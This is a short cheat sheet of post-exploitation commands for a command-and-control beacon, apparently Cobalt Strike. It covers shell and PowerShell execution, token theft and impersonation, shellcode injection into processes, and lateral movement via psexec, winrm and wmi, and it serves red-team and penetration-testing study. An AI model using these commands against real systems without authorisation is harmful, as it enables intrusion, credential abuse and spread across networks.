# Command execution

execute via cmd.exe

`shell <command>`

execute a command without cmd.exe

`run <command>`

Execute a command via powershell

```
powershell-import <script>
powershell <powershell command> 
```

Execute a local .NET executable as a post exploitation job. 

`execute-assembly <path to executable> <command line arguments>`


# Token impersonation

`steal_token <pid>`

When finished:

`rev2self`

`make_token <username> <password>

## Token store

Tokens cannot be transferred between beacons.

```
token-store steal <pid>
token-store show
token-store use <token id>
token-store remove <token id>
token-store remove-all
```
When finished:

`rev2self`

#Process injection

Injects shellcode into a process. 
Need to be an elevated context to inject into processes owned by other users. 
If the process is closed the beacon is lost.

```
inject <pid> <process architecture x64> <listener name>
```

#Lateral Movement

## Jump command
```
jump <method> <target> <listener>
```

Methods:

```
psexec
psexec64
psexec_psh
winrm
winrm64
```

## Remote-exec command

```
remote-exec <method> <target> <command>
```

Methods:

```
psexec
winrm
wmi
```
